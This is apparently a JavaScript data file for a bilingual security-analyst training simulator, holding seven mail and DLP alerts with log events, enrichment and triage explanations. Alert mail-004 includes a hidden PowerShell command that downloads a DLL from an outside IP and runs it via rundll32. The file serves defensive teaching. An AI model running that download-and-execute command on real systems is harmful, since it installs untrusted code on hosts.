// True Positive: mail and DLP alerts. host = gateway or proxy, user = recipient or sender inside the company.
(function () {
  const R = (ru, en) => ({ ru, en });

  window.ALERTS = (window.ALERTS || []).concat([
    {
      id: "mail-001", topic: "mail", severity: "high", ruleId: "MAIL-PHISH-008",
      rule: R("Переходы по ссылке из подозрительного письма", "Clicks on a link from a suspicious email"),
      query: "source=Mail verdict=suspicious | join msg_id [search source=Proxy]",
      hist: { start: "09:10", step: 5, data: [1, 1, 2, 1, 1, 0, 0, 0, 0, 0] },
      events: [
        { t: "09:12:04", eid: "MSG", host: "MAIL01", user: "", src: "203.0.113.25", info: "From=\"IT Support <it-support@corp-local.example>\" To=12_recipients Subject=\"Срочно: подтвердите учётную запись до 12:00\" SPF=pass DKIM=none Link=https://corp-local.example/owa/auth" },
        { t: "09:15:40", eid: "PROXY", host: "PROXY01", user: "d.orlova", src: "10.10.20.40", info: "GET https://corp-local.example/owa/auth status=200" },
        { t: "09:16:02", eid: "PROXY", host: "PROXY01", user: "d.orlova", src: "10.10.20.40", info: "POST https://corp-local.example/owa/auth.php status=302" },
        { t: "09:21:13", eid: "PROXY", host: "PROXY01", user: "m.belova", src: "10.10.30.22", info: "GET https://corp-local.example/owa/auth status=200" },
        { t: "09:31:47", eid: "OWA", host: "MAIL01", user: "d.orlova", src: "198.51.100.90", info: "OWA login success UA=\"python-requests/2.31\"" }
      ],
      enrich: [
        { title: R("Домен", "Domain"), name: "corp-local.example", rows: [
          [R("Регистрация", "Registered"), "21.12.2026"],
          [R("Корпоративный домен", "Corporate domain"), "corp.local"]
        ]},
        { title: R("Пользователь", "User"), name: "d.orlova", rows: [
          [R("Отдел", "Department"), R("бухгалтерия", "accounting")],
          [R("MFA", "MFA"), R("не подключена", "not enrolled")],
          [R("Входы в OWA с 198.51.100.90 ранее", "Prior OWA logins from 198.51.100.90"), "0"]
        ]}
      ],
      verdict: "attack", actions: ["block_account", "escalate"],
      mitre: "T1566.002 Spearphishing Link, T1078 Valid Accounts",
      explain: {
        ru: "Домен corp-local.example маскируется под корпоративный corp.local и зарегистрирован вчера. d.orlova не просто открыла страницу: POST значит, что она ввела пароль. Через 15 минут в её почту вошли с нового внешнего IP скриптом (python-requests). Учётка захвачена. Заблокировать и сбросить пароль, завершить сессии, эскалировать, удалить письмо у всех 12 получателей, заблокировать домен. m.belova только открыла страницу, но с ней тоже стоит поговорить.",
        en: "corp-local.example imitates the corporate corp.local and was registered yesterday. d.orlova did more than open the page: the POST means she entered her password. 15 minutes later her mailbox was accessed from a new external IP by a script (python-requests). The account is taken over. Disable it and reset the password, kill sessions, escalate, purge the email from all 12 recipients, block the domain. m.belova only opened the page, but talk to her too."
      }
    },
    {
      id: "mail-002", topic: "mail", severity: "critical", ruleId: "DLP-PII-002",
      rule: R("Отправка персональных данных на внешний адрес", "Personal data sent to an external address"),
      query: "source=DLP policy=\"PII customers\" direction=outbound",
      hist: { start: "18:40", step: 1, data: [0, 0, 0, 0, 0, 0, 0, 1, 0, 1, 0, 0] },
      events: [
        { t: "18:47:12", eid: "DLP", host: "DLP01", user: "s.lebedev", src: "10.10.30.31", info: "To=sergey.lebedev@mail.example Attachment=clients_2026.xlsx (2.1 MB) Matches: passport_rf x18412, phone x18977 Action=allow(monitor)" },
        { t: "18:49:05", eid: "DLP", host: "DLP01", user: "s.lebedev", src: "10.10.30.31", info: "To=sergey.lebedev@mail.example Attachment=contracts_terms.zip Matches: \"коммерческая тайна\" x41 Action=allow(monitor)" }
      ],
      enrich: [
        { title: R("Пользователь", "User"), name: "s.lebedev", rows: [
          [R("Отдел", "Department"), R("продажи, ведущий менеджер", "sales, senior manager")],
          [R("HR", "HR"), R("заявление об увольнении 18.12, последний день 27.12", "resignation 18.12, last day 27.12")]
        ]},
        { title: R("Получатель", "Recipient"), name: "sergey.lebedev@mail.example", rows: [
          [R("Тип", "Type"), R("публичная почта", "public webmail")],
          [R("Писем на этот адрес ранее", "Previous emails to it"), "0"]
        ]}
      ],
      verdict: "attack", actions: ["escalate", "block_account"],
      mitre: "T1048 Exfiltration Over Alternative Protocol",
      explain: {
        ru: "Сотрудник, который увольняется через пять дней, вечером отправил себе на личную почту базу из 18 тысяч клиентов с паспортными данными и архив с коммерческой тайной. Раньше на этот адрес он ничего не слал. Это утечка данных инсайдером. Эскалировать в IR вместе с юристами и HR, сохранить доказательства из архива DLP, ограничить доступ сотрудника. Политика DLP стояла в режиме мониторинга, поэтому ничего не заблокировала.",
        en: "An employee leaving in five days sent himself, to a personal mailbox, a database of 18 thousand customers with passport data and an archive marked as trade secret. He never emailed that address before. Insider data theft. Escalate to IR together with legal and HR, preserve the evidence from the DLP archive, restrict the employee's access. The DLP policy was in monitor mode, so nothing was blocked."
      }
    },
    {
      id: "mail-003", topic: "mail", severity: "medium", ruleId: "DLP-PII-001",
      rule: R("Паспортные данные в письме", "Passport data in an email"),
      query: "source=DLP pattern=passport_rf (regex \\d{4}\\s?\\d{6})",
      hist: { start: "11:15", step: 1, data: [0, 0, 0, 0, 0, 1, 0, 0, 0, 0] },
      events: [
        { t: "11:20:33", eid: "DLP", host: "DLP01", user: "e.ivanova", src: "10.10.20.21", info: "To=buh@supplier.example Subject=\"Счёт и договор\" Match=\"Счёт 4510 № 123456 от 20.12.2026\" Attachment=Счёт_4510.pdf passport_rf x1 Action=block" }
      ],
      enrich: [
        { title: R("Пользователь", "User"), name: "e.ivanova", rows: [[R("Отдел", "Department"), R("бухгалтерия", "accounting")]] },
        { title: R("Получатель", "Recipient"), name: "supplier.example", rows: [
          [R("Тип", "Type"), R("поставщик", "supplier")],
          [R("Переписка", "Correspondence"), R("с 2024, 312 писем", "since 2024, 312 emails")]
        ]},
        { title: R("Совпадение", "Match"), name: "passport_rf", rows: [
          [R("Текст", "Text"), "4510 123456"],
          [R("Контекст", "Context"), "«Счёт 4510 № 123456»"],
          [R("Других совпадений", "Other matches"), "0"]
        ]}
      ],
      verdict: "fp", actions: ["close"],
      mitre: "",
      explain: {
        ru: "Регулярное выражение паспорта ловит любые 4 + 6 цифр. Здесь это номер счёта в письме бухгалтерии давнему поставщику, других совпадений нет. Ложное срабатывание. Закрыть, разблокировать письмо и уточнить правило: искать рядом слова «паспорт», «выдан», «код подразделения», а не просто цифры.",
        en: "The passport regex catches any 4 + 6 digits. Here it is an invoice number in an accounting email to a long-standing supplier, with no other matches. False positive. Close it, release the email, and refine the rule to require context words like \"passport\", \"issued by\", \"department code\" rather than just digits."
      }
    },
    {
      id: "mail-004", topic: "mail", severity: "critical", ruleId: "MAIL-ATT-011",
      rule: R("Вредоносное вложение по вердикту песочницы", "Malicious attachment per sandbox verdict"),
      query: "source=Sandbox verdict=malicious | join msg_id [search source=Mail]",
      hist: { start: "13:00", step: 1, data: [0, 0, 1, 0, 0, 0, 1, 0, 0, 1, 1, 0] },
      events: [
        { t: "13:02:10", eid: "MSG", host: "MAIL01", user: "", src: "198.51.100.33", info: "From=\"Служба доставки <notify@delivery-track.example>\" To=40_recipients Attachment=Накладная_8841.iso Sandbox=pending Action=deliver" },
        { t: "13:06:31", eid: 1, host: "WS-LOG-02", user: "a.smirnov", src: "", info: "Image=powershell.exe ParentImage=explorer.exe CommandLine=\"powershell -w hidden -c iwr http://198.51.100.33/l.dll -OutFile $env:TEMP\\l.dll; rundll32 $env:TEMP\\l.dll,Start\"" },
        { t: "13:09:45", eid: "SANDBOX", host: "SANDBOX01", user: "", src: "", info: "Attachment=Накладная_8841.iso verdict=malicious contents=Накладная.lnk -> powershell" },
        { t: "13:10:02", eid: "MSG", host: "MAIL01", user: "", src: "", info: "Action=retro_quarantine delivered=40 quarantined=40 opened_before_quarantine=1 (a.smirnov 13:06)" }
      ],
      tree: { n: "explorer.exe", pid: 3388, user: "a.smirnov", kids: [
        { n: "powershell.exe", pid: 8120, cmd: "-w hidden -c iwr http://198.51.100.33/l.dll ...", flag: true, net: "198.51.100.33:80", kids: [
          { n: "rundll32.exe", pid: 8164, cmd: "%TEMP%\\l.dll,Start", flag: true }
        ]}
      ]},
      enrich: [
        { title: R("Пользователь", "User"), name: "a.smirnov", rows: [[R("Отдел", "Department"), R("логистика", "logistics")]] },
        { title: R("Домен", "Domain"), name: "delivery-track.example", rows: [[R("Регистрация", "Registered"), "20.12.2026"]] },
        { title: R("Почтовый шлюз", "Mail gateway"), name: "MAIL01", rows: [
          [R("Режим песочницы", "Sandbox mode"), R("доставка до вердикта", "deliver before verdict")]
        ]}
      ],
      verdict: "attack", actions: ["isolate", "escalate"],
      mitre: "T1566.001 Spearphishing Attachment, T1553.005 Mark-of-the-Web Bypass",
      explain: {
        ru: "Шлюз доставил письмо до вердикта песочницы, а вердикт пришёл через 7 минут. Ретро-карантин убрал письмо у всех 40 получателей, но a.smirnov успел открыть ISO, ярлык внутри запустил PowerShell, тот скачал DLL и запустил её через rundll32. ISO используют, чтобы обойти пометку «файл из интернета». Изолировать WS-LOG-02 и эскалировать. Шлюзу стоит задерживать вложения до вердикта.",
        en: "The gateway delivered the email before the sandbox verdict, which came 7 minutes later. Retro-quarantine pulled it from all 40 mailboxes, but a.smirnov had already opened the ISO: the shortcut inside launched PowerShell, which downloaded a DLL and ran it via rundll32. ISO files are used to bypass the Mark-of-the-Web. Isolate WS-LOG-02 and escalate. The gateway should hold attachments until the verdict."
      }
    },
    {
      id: "mail-005", topic: "mail", severity: "critical", ruleId: "MAIL-BEC-003",
      rule: R("Отображаемое имя совпадает с руководителем", "Display name matches an executive"),
      query: "source=Mail display_name IN (vip_list) sender_domain!=\"corp.local\"",
      hist: { start: "16:35", step: 5, data: [0, 1, 0, 0, 1, 0, 0, 0] },
      events: [
        { t: "16:40:11", eid: "MSG", host: "MAIL01", user: "e.ivanova", src: "203.0.113.48", info: "From=\"Андрей Викторов (генеральный директор) <a.viktorov.ceo@mail.example>\" To=e.ivanova Reply-To=finance.viktorov@mail.example Subject=\"Срочный платёж, конфиденциально\" Body=\"...оплатить сегодня до 18:00 по новым реквизитам, никому не сообщать...\"" },
        { t: "16:52:30", eid: "MSG", host: "MAIL01", user: "e.ivanova", src: "10.10.20.21", info: "From=e.ivanova To=finance.viktorov@mail.example Subject=\"RE: Срочный платёж, конфиденциально\" Attachment=Платёжка_проект.pdf" }
      ],
      enrich: [
        { title: R("VIP", "VIP"), name: R("Андрей Викторов", "Andrey Viktorov"), rows: [
          [R("Должность", "Title"), R("генеральный директор", "CEO")],
          [R("Корпоративная почта", "Corporate email"), "a.viktorov@corp.local"],
          [R("Календарь", "Calendar"), R("в отпуске до 09.01", "on vacation until 09.01")]
        ]},
        { title: R("Домен", "Domain"), name: "mail.example", rows: [[R("Тип", "Type"), R("публичная бесплатная почта", "free public webmail")]] }
      ],
      verdict: "attack", actions: ["escalate"],
      mitre: "T1534 Internal Spearphishing, T1656 Impersonation",
      explain: {
        ru: "Классическая схема BEC (CEO fraud): имя директора с публичной почты, другой Reply-To, срочность, «новые реквизиты» и просьба никому не говорить. Директор при этом в отпуске. Хуже всего то, что бухгалтер уже ответила и отправила проект платёжки. Эскалировать немедленно: позвонить в бухгалтерию и банку, остановить платёж. Блокировать учётку незачем, она не взломана.",
        en: "Classic BEC (CEO fraud): the CEO's name from a public mailbox, a different Reply-To, urgency, \"new bank details\" and a request to keep quiet. Meanwhile the CEO is on vacation. Worst of all, the accountant already replied with a draft payment order. Escalate immediately: call accounting and the bank, stop the payment. No reason to disable the account, it is not compromised."
      }
    },
    {
      id: "mail-006", topic: "mail", severity: "high", ruleId: "MAIL-PHISH-008",
      rule: R("Переходы по ссылке из подозрительного письма", "Clicks on a link from a suspicious email"),
      query: "source=Mail verdict=suspicious | join msg_id [search source=Proxy]",
      hist: { start: "10:00", step: 5, data: [3, 14, 11, 8, 5, 2, 1, 0, 0, 0] },
      events: [
        { t: "10:00:05", eid: "MSG", host: "MAIL01", user: "", src: "192.0.2.77", info: "From=\"HR <hr-bonus@benefits-portal.test>\" To=350_recipients Subject=\"Новогодняя премия: проверьте сумму\" X-Campaign=SEC-AWARE-2026-12" },
        { t: "10:04:12", eid: "PROXY", host: "PROXY01", user: "o.kim", src: "10.10.21.43", info: "GET https://benefits-portal.test/l/8f2a status=200" },
        { t: "10:05:40", eid: "PROXY", host: "PROXY01", user: "m.belova", src: "10.10.30.22", info: "GET https://benefits-portal.test/l/1c7e status=200" },
        { more: R("ещё 41 переход за 30 минут", "41 more clicks in 30 minutes") }
      ],
      enrich: [
        { title: R("IP-адрес", "IP address"), name: "192.0.2.77", rows: [
          [R("Владелец", "Owner"), R("платформа учебных фишинговых рассылок", "phishing awareness platform")],
          [R("Почтовый шлюз", "Mail gateway"), R("в белом списке", "allowlisted")]
        ]},
        { title: R("Service Desk", "Service Desk"), name: "CHG-1049", rows: [
          [R("Статус", "Status"), R("одобрена", "approved")],
          [R("Описание", "Description"), R("учебная фишинговая рассылка для всех сотрудников, организатор: отдел ИБ", "phishing awareness campaign for all staff, run by the security team")],
          [R("Дата", "Date"), "22.12 10:00"]
        ]},
        { title: R("Страница по ссылке", "Linked page"), name: "benefits-portal.test", rows: [
          [R("Содержимое", "Content"), R("обучающая заглушка, формы ввода пароля нет", "training landing page, no password form")]
        ]}
      ],
      verdict: "benign", actions: ["close"],
      mitre: "",
      explain: {
        ru: "То же правило, что и при настоящем фишинге, но это учебная рассылка отдела ИБ: платформа в белом списке, заголовок кампании, одобренная заявка, на странице обучение и нет формы пароля. Это шум. Закрыть. Клики пойдут в отчёт для обучения сотрудников, а не в инциденты.",
        en: "Same rule as real phishing, but this is the security team's awareness campaign: an allowlisted platform, a campaign header, an approved change, and a training page with no password form. Benign. Close it. The clicks go into the awareness report, not into incidents."
      }
    },
    {
      id: "mail-007", topic: "mail", severity: "medium", ruleId: "MAIL-AUTH-002",
      rule: R("Ошибка SPF у входящего письма", "Inbound email SPF failure"),
      query: "source=Mail direction=inbound spf=fail",
      hist: { start: "11:40", step: 5, data: [0, 1, 1, 0, 0, 0, 0, 0] },
      events: [
        { t: "11:45:02", eid: "MSG", host: "MAIL01", user: "e.ivanova", src: "198.51.100.120", info: "From=\"Бухгалтерия ООО Партнёр <buh@partner-supply.example>\" Subject=\"Акт сверки за ноябрь\" SPF=fail DKIM=pass(d=partner-supply.example) DMARC=pass Attachment=Акт_ноябрь.pdf Sandbox=clean" },
        { t: "11:52:10", eid: "MSG", host: "MAIL01", user: "e.ivanova", src: "198.51.100.120", info: "From=buh@partner-supply.example Subject=\"Счёт №1187\" SPF=fail DKIM=pass(d=partner-supply.example) DMARC=pass Attachment=Счёт_1187.pdf Sandbox=clean" }
      ],
      enrich: [
        { title: R("Отправитель", "Sender"), name: "partner-supply.example", rows: [
          [R("Переписка", "Correspondence"), R("с 2024, 228 писем, обычно SPF=pass", "since 2024, 228 emails, usually SPF=pass")],
          [R("DNS", "DNS"), R("MX и DKIM-ключ обновлены 20.12", "MX and DKIM key updated 20.12")]
        ]},
        { title: R("IP-адрес", "IP address"), name: "198.51.100.120", rows: [
          [R("Владелец", "Owner"), R("новый почтовый провайдер отправителя", "sender's new mail provider")],
          [R("В SPF-записи отправителя", "In sender SPF record"), R("нет", "no")]
        ]}
      ],
      verdict: "fp", actions: ["close"],
      mitre: "",
      explain: {
        ru: "SPF fail выглядит тревожно, но DKIM проходит с подписью домена отправителя, а значит, проходит и DMARC: письмо подлинное. Давний партнёр сменил почтового провайдера и не добавил новый IP в SPF-запись. Вложения чистые. Ложное срабатывание. Закрыть и попросить партнёра обновить SPF. Правилу лучше смотреть на итог DMARC, а не на один SPF.",
        en: "SPF fail looks alarming, but DKIM passes with the sender's own domain signature, so DMARC passes too: the email is genuine. A long-time partner switched mail providers and did not add the new IP to their SPF record. Attachments are clean. False positive. Close it and ask the partner to update SPF. The rule should look at the DMARC result rather than SPF alone."
      }
    }
  ]);
})();
